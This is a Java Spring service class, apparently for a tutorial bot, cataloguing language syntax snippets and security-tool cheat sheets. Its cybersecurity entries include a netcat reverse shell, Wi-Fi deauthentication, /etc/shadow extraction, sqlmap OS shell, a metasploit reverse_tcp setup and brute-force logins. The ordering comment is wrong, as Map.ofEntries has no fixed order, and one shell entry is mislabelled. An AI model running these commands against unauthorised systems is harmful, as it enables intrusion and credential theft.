package com.tardis_han.RP_public.bot.service;

import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;

import org.springframework.stereotype.Service;

@Service
public class ExampleCatalogService {

    public record ExampleItem(String title, String code) {
    }

    // LinkedHashMap bewahrt die Reihenfolge der Themen und Beispiele für stabile Indizes
    private final Map<String, String> descriptions = new LinkedHashMap<>();
    private final Map<String, Map<String, String>> examplesByTopic = new LinkedHashMap<>();

    public ExampleCatalogService() {
        initCatalog();
    }

    public boolean hasTopic(String topic) {
        return examplesByTopic.containsKey(topic);
    }

    public String getDescription(String topic) {
        return descriptions.getOrDefault(topic, "");
    }

    public List<String> getExampleTitles(String topic) {
        Map<String, String> topicExamples = examplesByTopic.get(topic);
        if (topicExamples == null) {
            return List.of();
        }
        return new ArrayList<>(topicExamples.keySet());
    }

    public Optional<ExampleItem> getExample(String topic, int index) {
        Map<String, String> topicExamples = examplesByTopic.get(topic);
        if (topicExamples == null) {
            return Optional.empty();
        }

        List<String> titles = new ArrayList<>(topicExamples.keySet());
        List<String> codes = new ArrayList<>(topicExamples.values());
        if (index < 0 || index >= titles.size()) {
            return Optional.empty();
        }

        return Optional.of(new ExampleItem(titles.get(index), codes.get(index)));
    }

    private void initCatalog() {
        // --- Web-Entwicklung ---
        registerTopic(
                "java",
                "Java is a strongly typed object-oriented programming language widely used for backend services, Spring applications, and enterprise systems.",
                Map.ofEntries(
                        Map.entry("Variables", "int a = 123;\nString s = \"Hello\";"),
                        Map.entry("Data Types", "int, double, boolean, char, String"),
                        Map.entry("Operators", "+, -, *, /, %, ++, --, ==, !=, >, <"),
                        Map.entry("Conditionals", "if(a>0){...} else {...}"),
                        Map.entry("Loops", "for(int i=0;i<10;i++){...}\nwhile(condition){...}"),
                        Map.entry("Arrays", "int[] arr = {1,2,3};"),
                        Map.entry("Lists", "List<String> list = new ArrayList<>();"),
                        Map.entry("Lambda", "(x) -> x*x"),
                        Map.entry("Functions", "public int sum(int a,int b){return a+b;}"),
                        Map.entry("Exceptions", "try{...} catch(Exception e){...}")
                )
        );

        registerTopic(
                "python",
                "Python is a versatile programming language used for backend development, automation, scripting, and data processing.",
                Map.ofEntries(
                        Map.entry("Variables", "a = 123\ns = \"Hello\""),
                        Map.entry("Data Types", "int, float, str, bool, list, dict, tuple"),
                        Map.entry("Operators", "+, -, *, /, %, **, ==, !=, >, <"),
                        Map.entry("Conditionals", "if a>0:\n    ...\nelse:\n    ..."),
                        Map.entry("Loops", "for i in range(10):\n    print(i)\nwhile condition:\n    ..."),
                        Map.entry("Lists", "lst = [1,2,3]"),
                        Map.entry("Dictionaries", "d = {'key':'value'}"),
                        Map.entry("Functions", "def sum(a,b): return a+b"),
                        Map.entry("Lambda", "square = lambda x: x*x"),
                        Map.entry("Exceptions", "try:\n    ...\nexcept Exception as e:\n    ...")
                )
        );

        registerTopic(
                "javascript",
                "JavaScript is a programming language used for interactive web interfaces and full-stack applications.",
                Map.ofEntries(
                        Map.entry("Variables", "let a = 123;\nconst s = \"Hello\";"),
                        Map.entry("Data Types", "Number, String, Boolean, Object, Array"),
                        Map.entry("Operators", "+, -, *, /, %, ++, --, ==, ==="),
                        Map.entry("Conditionals", "if(a>0){...} else {...}"),
                        Map.entry("Loops", "for(let i=0;i<10;i++){...}\nwhile(condition){...}"),
                        Map.entry("Arrays", "let arr = [1,2,3];"),
                        Map.entry("Functions", "function sum(a,b){return a+b;}"),
                        Map.entry("Arrow Functions", "const square = x => x*x;"),
                        Map.entry("Objects", "let obj = {key:'value'};"),
                        Map.entry("Exceptions", "try{...} catch(e){...}")
                )
        );

        registerTopic(
                "php",
                "PHP is a server-side scripting language widely used for web applications.",
                Map.ofEntries(
                        Map.entry("Variables", "$a = 123;\n$s = \"Hello\";"),
                        Map.entry("Data Types", "int, float, string, array, bool"),
                        Map.entry("Operators", "+, -, *, /, %, ++, --, ==, ==="),
                        Map.entry("Conditionals", "if($a>0){...} else {...}"),
                        Map.entry("Loops", "for($i=0;$i<10;$i++){...}\nwhile(condition){...}"),
                        Map.entry("Arrays", "$arr = [1,2,3];"),
                        Map.entry("Functions", "function sum($a,$b){return $a+$b;}"),
                        Map.entry("Exceptions", "try{...} catch(Exception $e){...}"),
                        Map.entry("Classes", "class MyClass{...}"),
                        Map.entry("Objects", "$obj = new MyClass();"),
                        Map.entry("Strings", "$s = \"Hello World\";")
                )
        );

        // --- Cybersecurity-Werkzeuge ---
        registerTopic(
                "nmap",
                "Nmap is a network scanner used to discover hosts, open ports, and running services.",
                Map.ofEntries(
                        Map.entry("Basic Scan", "nmap 192.168.1.1"),
                        Map.entry("SYN Scan", "nmap -sS 192.168.1.1"),
                        Map.entry("Aggressive Scan", "nmap -A 192.168.1.1"),
                        Map.entry("OS Detection", "nmap -O 192.168.1.1"),
                        Map.entry("Service Version", "nmap -sV 192.168.1.1"),
                        Map.entry("TCP Connect", "nmap -sT 192.168.1.1"),
                        Map.entry("UDP Scan", "nmap -sU 192.168.1.1"),
                        Map.entry("Top Ports", "nmap --top-ports 100 192.168.1.1"),
                        Map.entry("Script Scan", "nmap -sC 192.168.1.1"),
                        Map.entry("Traceroute", "nmap --traceroute 192.168.1.1")
                )
        );

        registerTopic(
                "wireshark",
                "Wireshark is a network protocol analyzer used for packet inspection and traffic diagnostics.",
                Map.ofEntries(
                        Map.entry("Capture Filter", "ip host 192.168.1.1"),
                        Map.entry("Display Filter", "tcp.port==80"),
                        Map.entry("Follow TCP Stream", "Follow -> TCP Stream"),
                        Map.entry("Export Packets", "File -> Export Specified Packets"),
                        Map.entry("Protocol Hierarchy", "Statistics -> Protocol Hierarchy"),
                        Map.entry("IO Graphs", "Statistics -> IO Graphs"),
                        Map.entry("Name Resolution", "View -> Name Resolution"),
                        Map.entry("Coloring Rules", "View -> Coloring Rules"),
                        Map.entry("Packet Details", "Click on a packet -> Details"),
                        Map.entry("Packet Bytes", "Click on a packet -> Bytes")
                )
        );

        registerTopic(
                "wifi",
                "Wireless security fundamentals including encryption modes and interface diagnostics.",
                Map.ofEntries(
                        Map.entry("WPA2 Setup", "Configure router WPA2 password and SSID"),
                        Map.entry("WEP Setup", "Configure router WEP key"),
                        Map.entry("Monitor Mode", "sudo airmon-ng start wlan0"),
                        Map.entry("Scan Networks", "sudo airodump-ng wlan0mon"),
                        Map.entry("Capture Handshake", "sudo airodump-ng --bssid <BSSID> -c <channel> wlan0mon"),
                        Map.entry("Deauth Attack", "sudo aireplay-ng --deauth 10 -a <BSSID> wlan0mon"),
                        Map.entry("Check Encryption", "iwconfig wlan0mon"),
                        Map.entry("Disable Interface", "sudo airmon-ng stop wlan0mon"),
                        Map.entry("Enable Interface", "sudo ifconfig wlan0 up"),
                        Map.entry("Reconnect", "nmcli device wifi connect <SSID>")
                )
        );

        registerTopic(
                "aircrack-ng",
                "Aircrack-ng is a suite of command-line tools for auditing wireless network security.",
                Map.ofEntries(
                        Map.entry("WEP Crack", "aircrack-ng capturefile.cap -w wordlist.txt"),
                        Map.entry("WPA Handshake Capture", "airodump-ng wlan0mon"),
                        Map.entry("Dictionary Attack", "aircrack-ng -w wordlist.txt capture.cap"),
                        Map.entry("Brute Force", "aircrack-ng -b <BSSID> capture.cap"),
                        Map.entry("Replay Attack", "aireplay-ng -9 wlan0mon"),
                        Map.entry("Deauth Attack", "aireplay-ng --deauth 10 -a <BSSID> wlan0mon"),
                        Map.entry("Fake Authentication", "aireplay-ng -1 0 -a <BSSID> -h <MAC> wlan0mon"),
                        Map.entry("ARPPoison", "arpspoof -i wlan0mon -t <target> -r <router>"),
                        Map.entry("Capture All", "airodump-ng wlan0mon"),
                        Map.entry("Crack WPA2", "aircrack-ng -w wordlist.txt capture.cap")
                )
        );

        registerTopic(
                "metasploit",
                "Metasploit Framework is a modular platform for vulnerability research and exploit testing in lab environments.",
                Map.ofEntries(
                        Map.entry("Start Console", "msfconsole"),
                        Map.entry("Search for Module", "search <exploit_name>"),
                        Map.entry("Use a Module", "use exploit/windows/smb/ms08_067_netapi"),
                        Map.entry("Show Options", "show options"),
                        Map.entry("Set Target Host", "set RHOSTS <target_ip>"),
                        Map.entry("Set Payload", "set payload windows/meterpreter/reverse_tcp"),
                        Map.entry("Set Listening Host", "set LHOST <your_ip>"),
                        Map.entry("Run Exploit", "exploit"),
                        Map.entry("Background Session", "background"),
                        Map.entry("List Sessions", "sessions -l")
                )
        );

        registerTopic(
                "burp_suite",
                "Burp Suite is an intercepting proxy and testing toolkit for web application security.",
                Map.ofEntries(
                        Map.entry("Proxy Interception", "Proxy -> Intercept -> Intercept is on/off"),
                        Map.entry("Send to Repeater", "Right-click on request -> Send to Repeater"),
                        Map.entry("Send to Intruder", "Right-click on request -> Send to Intruder"),
                        Map.entry("Decoder", "Use Decoder tab to encode/decode data"),
                        Map.entry("Scanner", "Right-click on target -> Actively scan this host"),
                        Map.entry("Target Scope", "Target -> Scope -> Add to scope"),
                        Map.entry("Spidering", "Right-click on target -> Spider this host"),
                        Map.entry("Search", "Target -> Search for keywords or regex")
                )
        );

        registerTopic(
                "sqlmap",
                "sqlmap is an open-source tool for detecting and testing SQL injection vulnerabilities.",
                Map.ofEntries(
                        Map.entry("Basic Injection Test", "sqlmap -u \"http://test.com/page.php?id=1\""),
                        Map.entry("List Databases", "sqlmap -u \"URL\" --dbs"),
                        Map.entry("List Tables in DB", "sqlmap -u \"URL\" -D <database_name> --tables"),
                        Map.entry("Dump Table Data", "sqlmap -u \"URL\" -D <db> -T <table> --dump"),
                        Map.entry("Crawl a Site", "sqlmap -u \"URL\" --crawl=2"),
                        Map.entry("Use POST data", "sqlmap -u \"URL\" --data=\"id=1&user=test\""),
                        Map.entry("OS Shell", "sqlmap -u \"URL\" --os-shell"),
                        Map.entry("Increase Risk/Level", "sqlmap -u \"URL\" --level=5 --risk=3")
                )
        );

        registerTopic(
                "john_the_ripper",
                "John the Ripper is a password auditing utility supporting multiple hash formats.",
                Map.ofEntries(
                        Map.entry("Basic Crack", "john password-hashes.txt"),
                        Map.entry("Use Wordlist", "john --wordlist=wordlist.txt password-hashes.txt"),
                        Map.entry("Specify Format", "john --format=raw-md5 --wordlist=wl.txt hashes.txt"),
                        Map.entry("Show Cracked Passwords", "john --show password-hashes.txt"),
                        Map.entry("Incremental Mode", "john --incremental password-hashes.txt"),
                        Map.entry("Unshadow", "unshadow /etc/passwd /etc/shadow > pass.txt")
                )
        );

        registerTopic(
                "hashcat",
                "Hashcat is a high-performance password recovery utility using CPU/GPU acceleration.",
                Map.ofEntries(
                        Map.entry("Dictionary Attack (MD5)", "hashcat -m 0 -a 0 hashes.txt wordlist.txt"),
                        Map.entry("Brute-Force Attack (WPA2)", "hashcat -m 2500 -a 3 capture.hccapx ?d?d?d?d?d?d?d?d"),
                        Map.entry("Show Hash Types", "hashcat --help"),
                        Map.entry("Run Benchmark", "hashcat -b"),
                        Map.entry("Combination Attack", "hashcat -m 0 -a 1 hashes.txt wordlist1.txt wordlist2.txt"),
                        Map.entry("Use Rules", "hashcat -m 0 -a 0 hashes.txt wordlist.txt -r rules/best64.rule")
                )
        );

        registerTopic(
                "hydra",
                "Hydra is a network authentication testing tool supporting multiple protocols.",
                Map.ofEntries(
                        Map.entry("FTP Brute-force", "hydra -l user -P passlist.txt ftp://192.168.1.1"),
                        Map.entry("SSH Brute-force", "hydra -L userlist.txt -p password ssh://192.168.1.1"),
                        Map.entry("HTTP POST Form", "hydra -l admin -P pass.txt 10.0.0.1 http-post-form \"/login.php:user=^USER^&pass=^PASS^:F=Login failed\""),
                        Map.entry("Verbose Mode", "hydra -V -l user -P passlist.txt ftp://192.168.1.1"),
                        Map.entry("Use 4 Threads", "hydra -t 4 -l user -P passlist.txt ftp://192.168.1.1")
                )
        );

        registerTopic(
                "gobuster",
                "Gobuster enumerates directories, files, DNS subdomains, and virtual hosts.",
                Map.ofEntries(
                        Map.entry("Directory Brute-force", "gobuster dir -u http://example.com -w /usr/share/wordlists/dirb/common.txt"),
                        Map.entry("Specify Extensions", "gobuster dir -u http://example.com -w list.txt -x php,html,txt"),
                        Map.entry("DNS Subdomain Brute-force", "gobuster dns -d example.com -w subdomains.txt"),
                        Map.entry("VHost Brute-force", "gobuster vhost -u http://example.com -w vhosts.txt"),
                        Map.entry("Set Threads", "gobuster dir -u http://example.com -w list.txt -t 50")
                )
        );

        registerTopic(
                "netcat",
                "Netcat is a networking utility for reading and writing TCP/UDP connections.",
                Map.ofEntries(
                        Map.entry("Listen on a Port", "nc -lvnp 4444"),
                        Map.entry("Connect to a Port", "nc 192.168.1.1 4444"),
                        Map.entry("Banner Grabbing", "nc -v 192.168.1.1 80"),
                        Map.entry("Simple File Transfer (Receiver)", "nc -lvnp 4444 > received_file"),
                        Map.entry("Simple File Transfer (Sender)", "nc 192.168.1.1 4444 < file_to_send"),
                        Map.entry("Reverse Shell (Listener)", "nc -lvnp 4444 -e /bin/bash"),
                        Map.entry("Reverse Shell (Target)", "nc 192.168.1.10 4444 -e /bin/bash")
                )
        );

        registerTopic(
                "owasp_zap",
                "OWASP ZAP is an open-source scanner and proxy for web application security testing.",
                Map.ofEntries(
                        Map.entry("Quick Start Scan", "In UI: Quick Start -> URL to attack -> Attack"),
                        Map.entry("Manual Explore", "Configure browser proxy to ZAP (localhost:8080) and explore the site."),
                        Map.entry("Active Scan", "Right-click a site in the Sites tree -> Attack -> Active Scan"),
                        Map.entry("Spider", "Right-click a site -> Attack -> Spider"),
                        Map.entry("AJAX Spider", "Use after standard spider for JS-heavy sites."),
                        Map.entry("Fuzzing", "Right-click a request -> Fuzz. Select payload locations and add payloads.")
                )
        );

        registerTopic(
                "nikto",
                "Nikto is a web server scanner checking for common misconfigurations and outdated components.",
                Map.ofEntries(
                        Map.entry("Basic Scan", "nikto -h http://example.com"),
                        Map.entry("Scan a specific port", "nikto -h http://example.com -p 8080"),
                        Map.entry("Output to File", "nikto -h http://example.com -o report.html -F html"),
                        Map.entry("Update Plugins", "nikto -update"),
                        Map.entry("Use Proxy", "nikto -h http://example.com -useproxy http://localhost:8080")
                )
        );

        registerTopic(
                "maltego",
                "Maltego is a tool for open-source intelligence (OSINT) and link analysis.",
                Map.ofEntries(
                        Map.entry("Create a Graph", "File -> New Graph"),
                        Map.entry("Add Entity", "Drag an entity (e.g., Domain) from the palette to the graph."),
                        Map.entry("Run a Transform", "Right-click an entity -> Run Transform -> Choose transform (e.g., To DNS Name)"),
                        Map.entry("OSINT on Person", "Use Person entity, run transforms for email, social media."),
                        Map.entry("Infrastructure Mapping", "Start with a Domain, find DNS, IPs, Netblocks.")
                )
        );

        registerTopic(
                "the_harvester",
                "theHarvester gathers public OSINT data such as subdomains, hosts, and email addresses.",
                Map.ofEntries(
                        Map.entry("Basic Enumeration", "theharvester -d example.com -b google"),
                        Map.entry("Use All Sources", "theharvester -d example.com -b all"),
                        Map.entry("Limit Results", "theharvester -d example.com -b google -l 200"),
                        Map.entry("Save to HTML file", "theharvester -d example.com -b all -f report.html"),
                        Map.entry("DNS Brute Force", "theharvester -d example.com -b baidu -c")
                )
        );
    }

    private void registerTopic(String topic, String description, Map<String, String> examples) {
        descriptions.put(topic, description);
        // Kopiert Einträge in eine LinkedHashMap, damit die Reihenfolge deterministisch bleibt
        examplesByTopic.put(topic, new LinkedHashMap<>(examples));
    }
}